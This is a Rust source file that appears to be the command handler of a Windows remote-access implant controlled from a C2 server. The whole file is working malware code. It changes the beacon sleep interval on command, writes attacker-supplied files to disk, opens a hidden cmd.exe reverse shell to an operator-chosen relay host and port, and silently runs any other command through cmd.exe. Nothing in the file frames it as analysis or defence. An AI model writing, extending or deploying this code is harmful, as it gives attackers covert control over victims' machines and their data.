// exec.rs
// Dispatch incoming commands and execute shell commands via cmd.exe.
// Supported control commands:
//   DIE                                         — exit the process cleanly
//   SLEEP:<millis>                              — update beacon sleep interval
//   UPLOAD:<b64(remote_path)>:<b64(data)>       — write file to disk
//   REVSHELL:<host>:<port>:<8-hex-token>        — TCP reverse shell via station relay
// All other input is executed as a shell command via cmd.exe.

use base64::{engine::general_purpose::STANDARD as B64, Engine};
use std::io::{Read, Write};
use std::os::windows::process::CommandExt;
use std::process::Command;
use std::sync::atomic::{AtomicU32, Ordering};

const CREATE_NO_WINDOW: u32 = 0x08000000;

/// Beacon sleep interval in milliseconds set by the C2 at runtime.
/// 0 = use built-in default random range.
pub static SLEEP_MS: AtomicU32 = AtomicU32::new(0);

pub fn run(cmd: &str) -> String {
    if cmd == "DIE" {
        std::process::exit(0);
    }
    if let Some(rest) = cmd.strip_prefix("SLEEP:") {
        return handle_sleep(rest);
    }
    if let Some(rest) = cmd.strip_prefix("UPLOAD:") {
        return handle_upload(rest);
    }
    if let Some(rest) = cmd.strip_prefix("REVSHELL:") {
        return handle_revshell(rest);
    }
    shell(cmd)
}

fn handle_sleep(arg: &str) -> String {
    match arg.trim().parse::<u32>() {
        Ok(ms) => {
            SLEEP_MS.store(ms, Ordering::Relaxed);
            format!("sleep interval updated to {}ms", ms)
        }
        Err(_) => "sleep error: invalid interval".to_string(),
    }
}

fn handle_upload(args: &str) -> String {
    // args = "<b64(remote_path)>:<b64(file_data)>"
    // Both path and data are base64-encoded so neither segment contains ':'
    let Some((b64_path, b64_data)) = args.split_once(':') else {
        return "upload error: malformed payload".to_string();
    };
    let remote_path = match B64.decode(b64_path) {
        Ok(b) => match String::from_utf8(b) {
            Ok(s)  => s,
            Err(_) => return "upload error: invalid path encoding".to_string(),
        },
        Err(e) => return format!("upload error: path decode failed: {e}"),
    };
    let data = match B64.decode(b64_data) {
        Ok(d)  => d,
        Err(e) => return format!("upload error: data decode failed: {e}"),
    };
    match std::fs::File::create(&remote_path) {
        Ok(mut f) => match f.write_all(&data) {
            Ok(_)  => format!("uploaded {} bytes to {}", data.len(), remote_path),
            Err(e) => format!("upload error: write failed: {e}"),
        },
        Err(e) => format!("upload error: could not create {}: {e}", remote_path),
    }
}

fn handle_revshell(arg: &str) -> String {
    // arg = "host:port:hextoken"  (token is 8 hex chars = 4 bytes)
    let parts: Vec<&str> = arg.trim().splitn(3, ':').collect();
    let (host, port_str, token_hex) = match parts.as_slice() {
        [h, p, t] => (*h, *p, *t),
        _ => return "revshell: expected host:port:token".to_string(),
    };
    let port: u16 = match port_str.parse() {
        Ok(p)  => p,
        Err(_) => return format!("revshell: invalid port '{port_str}'"),
    };
    if token_hex.len() != 8 {
        return "revshell: token must be 8 hex chars".to_string();
    }
    let token: Vec<u8> = (0..8)
        .step_by(2)
        .filter_map(|i| u8::from_str_radix(&token_hex[i..i + 2], 16).ok())
        .collect();
    if token.len() != 4 {
        return "revshell: invalid token".to_string();
    }

    use std::net::TcpStream;
    use std::process::{Command as Cmd, Stdio};
    use std::thread;

    // Connect to relay and present session token
    let mut relay = match TcpStream::connect(format!("{host}:{port}")) {
        Ok(s)  => s,
        Err(e) => return format!("revshell: connect {host}:{port} failed: {e}"),
    };
    if relay.write_all(&token).is_err() {
        return "revshell: token send failed".to_string();
    }

    // Spawn cmd.exe with piped stdio
    let mut child = match Cmd::new("cmd.exe")
        .creation_flags(CREATE_NO_WINDOW)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
    {
        Ok(c)  => c,
        Err(e) => return format!("revshell: spawn failed: {e}"),
    };

    let mut child_stdin  = child.stdin.take().unwrap();
    let mut child_stdout = child.stdout.take().unwrap();
    let mut child_stderr = child.stderr.take().unwrap();

    // relay → cmd stdin
    let r_in = relay.try_clone().unwrap();
    let t_in = thread::spawn(move || {
        let mut sock = r_in;
        let mut buf  = [0u8; 1024];
        loop {
            match sock.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => if child_stdin.write_all(&buf[..n]).is_err() { break },
            }
        }
    });

    // cmd stdout → relay
    let r_out = relay.try_clone().unwrap();
    let t_out = thread::spawn(move || {
        let mut sock = r_out;
        let mut buf  = [0u8; 1024];
        loop {
            match child_stdout.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => if sock.write_all(&buf[..n]).is_err() { break },
            }
        }
    });

    // cmd stderr → relay
    let r_err = relay.try_clone().unwrap();
    let t_err = thread::spawn(move || {
        let mut sock = r_err;
        let mut buf  = [0u8; 1024];
        loop {
            match child_stderr.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => if sock.write_all(&buf[..n]).is_err() { break },
            }
        }
    });

    // Block until stdout relay ends (operator closed connection or process exited)
    let _ = t_out.join();

    // Kill child, clean up
    let _ = child.kill();
    let _ = child.wait();
    let _ = t_in.join();
    let _ = t_err.join();

    "revshell: session ended".to_string()
}

fn shell(cmd: &str) -> String {
    match Command::new("cmd")
        .args(["/c", cmd])
        .creation_flags(CREATE_NO_WINDOW)
        .output()
    {
        Ok(out) => {
            let stdout = String::from_utf8_lossy(&out.stdout);
            let stderr = String::from_utf8_lossy(&out.stderr);
            let combined = format!("{}{}", stdout, stderr).trim().to_string();
            if combined.is_empty() {
                "Output returned Null".to_string()
            } else {
                combined
            }
        }
        Err(e) => format!("Execution error: {e}"),
    }
}
